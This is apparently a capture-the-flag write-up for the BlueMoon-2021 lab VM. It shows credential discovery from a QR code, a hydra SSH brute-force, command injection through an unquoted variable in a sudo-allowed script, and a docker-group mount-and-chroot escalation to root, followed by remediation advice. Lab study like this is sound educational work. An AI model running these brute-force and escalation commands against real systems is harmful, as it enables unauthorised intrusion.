# Lab-3-BlueMoon-Penetration-Test
Lab 3 BlueMoon Penetration testing 
# BlueMoon-2021 Penetration Test Walkthrough

- **Target:** `10.0.2.3` (BlueMoon-2021, Debian GNU/Linux 10, Kernel `4.19.0-14-amd64`)
- **Open Ports:** `21` (FTP - `vsFTPd 3.0.3`), `22` (SSH), `80` (HTTP)
- **Root Flag:** `Fl4g{r00t-H4ckTh3P14n3t0nc34g41n}`

## Executive Summary & Attack Chain

Full administrative (`root`) compromise on **BlueMoon-2021** (`10.0.2.3`) was achieved across four phases:

1. **Reconnaissance & Credential Discovery:** Decoded `qr_code.png` using `zbarimg` to extract hardcoded FTP credentials (`userftp` / `ftpp@ssword`).
2. **FTP Enumeration & Initial Access:** Connected to FTP in passive mode, downloaded `information.txt` and `p_lists.txt`, and ran `hydra` against SSH (`10.0.2.3:22`) to recover `robin`'s password (`k4rv3ndh4nh4ck3r`).
3. **Horizontal Privilege Escalation (`robin` $\rightarrow$ `jerry`):** Abused `NOPASSWD` `sudo` permission to execute `/home/robin/project/feedback.sh` as user `jerry`, injecting `/bin/bash` into the unquoted `$feedback` command variable.
4. **Vertical Privilege Escalation (`jerry` $\rightarrow$ `root`):** Leveraged `jerry`'s membership in the `docker` group (`114(docker)`) to mount the host root filesystem (`/`) into an `alpine:latest` container and `chroot` into the host as `root`.


## Step-by-Step Walkthrough

### 1. Credential Discovery via QR Code
Scanning `qr_code.png` with `zbarimg` decoded a shell snippet containing plaintext FTP credentials for the target host:

```bash
zbarimg qr_code.png
```

- **FTP Username:** `userftp`
- **FTP Password:** `ftpp@ssword`

### 2. FTP Enumeration & Initial Access (SSH)
Authenticating to `vsFTPd 3.0.3` on port `21` and enabling passive mode (`passive`) prevented data-connection bind errors and exposed two files in the FTP directory: `information.txt` and `p_lists.txt`.

```bash
ftp 10.0.2.3
# Name: userftp
# Password: ftpp@ssword
passive
ls -la
get information.txt
get p_lists.txt
bye
```

Reading `information.txt` pointed to user `robin` and noted that `p_lists.txt` contained candidate passwords. Running `hydra` against SSH (`ssh://10.0.2.3:22`) with username `robin` and `p_lists.txt` found the valid password and enabled an interactive SSH session as `robin`:

```bash
cat information.txt
cat p_lists.txt
hydra -l robin -P p_lists.txt -s 22 -t 4 -f ssh://10.0.2.3
ssh robin@10.0.2.3
```

- **SSH Credentials:** `robin` : `k4rv3ndh4nh4ck3r`

### 3. Privilege Escalation: `robin` to `jerry`
Local enumeration as `robin` (`id` and `sudo -l`) revealed that `robin` could run `/home/robin/project/feedback.sh` as user `jerry` with `NOPASSWD`. Inspecting `/home/robin/project/feedback.sh` (`-r-xr--r-x`, owned by `robin:robin`) showed that user input from the feedback prompt was stored in `$feedback` and executed directly without sanitization or quoting:

```bash
id
sudo -l
ls -la /home/robin/project
cat /home/robin/project/feedback.sh
```

```bash
#!/bin/bash
clear
echo -e "Script For FeedBack\n"
read -p "Enter Your Name : " name
echo ""
read -p "Enter You Feedback About This Target Machine : " feedback
echo ""
$feedback 2>/dev/null
echo -e "\nThanks For Your FeedBack...\n"
```

Running `feedback.sh` via `sudo -u jerry`, entering a name, and typing `/bin/bash` at the feedback prompt executed `/bin/bash` as `jerry`. Because `stderr` is redirected to `/dev/null` (`$feedback 2>/dev/null`), the interactive prompt is suppressed, but typing commands such as `id` prints `stdout` normally and confirms `uid=1002(jerry)`:

```bash
sudo -u jerry /home/robin/project/feedback.sh
# Enter Your Name : jerry
# Enter You Feedback About This Target Machine : /bin/bash
id
```

![Entering /bin/bash at the feedback prompt](images/WhatsApp%20Image%202026-12-06%20at%2012.06.09%20AM.JPEG)

### 4. Privilege Escalation: `jerry` to `root`
Checking `id` as `jerry` revealed membership in the `docker` group (`groups=1002(jerry),114(docker)`). Listing local Docker images (`docker images`) confirmed that `alpine:latest` was present on the system. Mounting the host root directory (`/`) inside a container at `/mnt` and running `chroot /mnt sh` granted a `root` shell (`uid=0(root)`) and access to `/root/root.txt`:

```bash
docker images
docker run -v /:/mnt --rm -it alpine chroot /mnt sh
id
ls -la /root
cat /root/root.txt
```

- **Root Flag:** `Fl4g{r00t-H4ckTh3P14n3t0nc34g41n}`

![id confirming jerry belongs to the docker group](images/WhatsApp%20Image%202026-12-06%20at%2012.07.24%20AM.JPEG)
![Docker container chroot escalation and root flag](images/WhatsApp%20Image%202026-12-06%20at%2012.10.29%20AM.JPEG)

---

## Remediation Recommendations

- **Remove Hardcoded Credentials & Password Lists:** Do not embed credentials in publicly accessible QR codes or store password lists (`p_lists.txt`) on FTP shares; disable unnecessary FTP access or use SFTP with strong key/password controls.
- **Eliminate Command Injection in `feedback.sh`:** Never execute unquoted user input (`$feedback`) as a command. Treat input strictly as data (for example, `printf '\%s\n' "$feedback" >> /var/log/feedback.log`) and audit `sudoers` rules to avoid granting `NOPASSWD` execution on scripts that run user-supplied commands.
- **Harden `docker` Group Membership:** Remove standard users such as `jerry` from the `docker` group, as local access to the Docker socket provides root-equivalent privileges on the host.
````[cite: 1, 2, 3, 4, 6, 7, 8]

